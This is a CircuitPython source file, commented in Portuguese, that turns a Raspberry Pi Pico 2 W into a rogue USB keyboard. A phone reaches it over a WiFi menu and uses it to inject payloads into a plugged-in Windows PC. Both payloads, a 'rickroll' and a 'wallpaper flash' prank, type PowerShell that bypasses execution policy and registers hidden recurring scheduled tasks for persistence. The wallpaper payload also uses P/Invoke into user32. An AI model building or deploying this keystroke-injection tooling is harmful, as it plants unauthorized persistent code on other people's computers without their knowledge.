# code.py - Menu WiFi de payloads (Raspberry Pi Pico 2 W)
#
# Fluxo:
#   1. Pluga o Pico no PC (USB) -> ele e um teclado + sobe a rede WiFi "PicoMenu".
#   2. Conecta o celular na rede PicoMenu.
#   3. Abre http://192.168.4.1 no navegador do celular.
#   4. Toca no payload -> o Pico DIGITA ele no PC via HID.
#
# O payload roda no PC plugado, nao no celular. O celular so e o controle remoto.
# Requer em /lib: adafruit_hid, adafruit_httpserver
# (Windows ABNT2: troque o layout US pelo pt-br, varios payloads tem simbolos.)

import time
import wifi
import socketpool
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS
from adafruit_hid.keycode import Keycode
from adafruit_httpserver import Server, Request, Response

kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)


def abrir_powershell():
    kbd.send(Keycode.WINDOWS, Keycode.R)
    time.sleep(0.6)
    layout.write("powershell\n")
    time.sleep(1.5)


def digitar_linhas(linhas):
    for ln in linhas:
        layout.write(ln)
        kbd.send(Keycode.ENTER)
        time.sleep(0.15)


# ----------------- payloads -----------------
def payload_rickroll():
    abrir_powershell()
    digitar_linhas([
        '$p="$env:APPDATA\\rr.ps1"',
        'Set-Content $p \'if ((Get-Random -Minimum 1 -Maximum 5) -eq 1){$w=New-Object -ComObject WScript.Shell;1..50|%{$w.SendKeys([char]175)};Start-Process "https://www.youtube.com/watch?v=dQw4w9WgXcQ"}\'',
        '$a=New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-WindowStyle Hidden -ExecutionPolicy Bypass -File `"$p`""',
        '$t=New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 15)',
        'Register-ScheduledTask -TaskName "RickRollPrank" -Action $a -Trigger $t -Force',
    ])


def payload_wallflash():
    abrir_powershell()
    digitar_linhas([
        '$dir="$env:APPDATA\\wpflash"; New-Item -ItemType Directory -Force -Path $dir | Out-Null',
        '$ps1="$dir\\wpflash.ps1"; $vbs="$dir\\wpflash.vbs"',
        '(Get-ItemProperty "HKCU:\\Control Panel\\Desktop" -Name WallPaper).WallPaper | Set-Content "$dir\\orig.txt"',
        '$src=(Get-Volume -FileSystemLabel CIRCUITPY).DriveLetter; if($src){ Copy-Item "$($src):\\imgs\\*" $dir -Force }',
        "@'",
        'Add-Type @"',
        'using System;',
        'using System.Runtime.InteropServices;',
        'public class WP {',
        '  [DllImport("user32.dll", CharSet=CharSet.Auto)] public static extern int SystemParametersInfo(int a,int b,string c,int d);',
        '  [DllImport("user32.dll")] public static extern void keybd_event(byte vk, byte scan, uint flags, IntPtr extra);',
        '}',
        '"@',
        'function Show-Desktop { [WP]::keybd_event(0x5B,0,0,[IntPtr]::Zero); [WP]::keybd_event(0x44,0,0,[IntPtr]::Zero); [WP]::keybd_event(0x44,0,2,[IntPtr]::Zero); [WP]::keybd_event(0x5B,0,2,[IntPtr]::Zero) }',
        'if ((Get-Random -Minimum 1 -Maximum 3) -eq 1) {',
        '$orig=(Get-Content "$env:APPDATA\\wpflash\\orig.txt" -Raw -ErrorAction SilentlyContinue); if($orig){$orig=$orig.Trim()}; if(-not $orig){$orig=(Get-ItemProperty "HKCU:\\Control Panel\\Desktop" -Name WallPaper).WallPaper}',
        '$imgs=Get-ChildItem "$env:APPDATA\\wpflash\\*" -Include *.jpg,*.jpeg,*.png,*.bmp',
        'if($imgs){ $pick=($imgs|Get-Random).FullName; Show-Desktop; Start-Sleep -Milliseconds 300; [WP]::SystemParametersInfo(0x0014,0,$pick,0x03); Start-Sleep -Seconds 3; [WP]::SystemParametersInfo(0x0014,0,$orig,0x03); Show-Desktop }',
        '}',
        "'@ | Set-Content $ps1",
        'Set-Content $vbs (\'CreateObject("WScript.Shell").Run "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File ""\' + $ps1 + \'""", 0, False\')',
        '$a=New-ScheduledTaskAction -Execute "wscript.exe" -Argument (\'"\' + $vbs + \'"\')',
        '$t=New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 120)',
        'Register-ScheduledTask -TaskName "WallFlash" -Action $a -Trigger $t -Force',
    ])


# registra os payloads aqui; a pagina se monta sozinha a partir do dicionario
PAYLOADS = {
    "rickroll":  ("Instalar Rickroll", payload_rickroll),
    "wallflash": ("Instalar Wallpaper Flash", payload_wallflash),
}


# ----------------- WiFi (access point) + web -----------------
wifi.radio.start_ap(ssid="PicoMenu", password="trollzinho")
pool = socketpool.SocketPool(wifi.radio)
server = Server(pool, debug=False)


def pagina(msg=""):
    botoes = ""
    for key, (label, _) in PAYLOADS.items():
        botoes += (f'<a href="/run/{key}">'
                   f'<button style="font-size:22px;padding:14px;margin:8px;width:90%">{label}</button>'
                   f'</a><br>')
    aviso = f"<p><b>{msg}</b></p>" if msg else ""
    return ("<html><head><meta name='viewport' content='width=device-width,initial-scale=1'></head>"
            "<body style='font-family:sans-serif;text-align:center'>"
            f"<h2>Pico Payloads</h2>{aviso}{botoes}</body></html>")


@server.route("/")
def index(request: Request):
    return Response(request, pagina(), content_type="text/html")


@server.route("/run/<name>")
def run(request: Request, name=None):
    if name in PAYLOADS:
        PAYLOADS[name][1]()
        return Response(request, pagina(f"Executado: {name}"), content_type="text/html")
    return Response(request, pagina("payload desconhecido"), content_type="text/html")


print("AP no ar. IP:", wifi.radio.ipv4_address_ap)
server.serve_forever(str(wifi.radio.ipv4_address_ap))
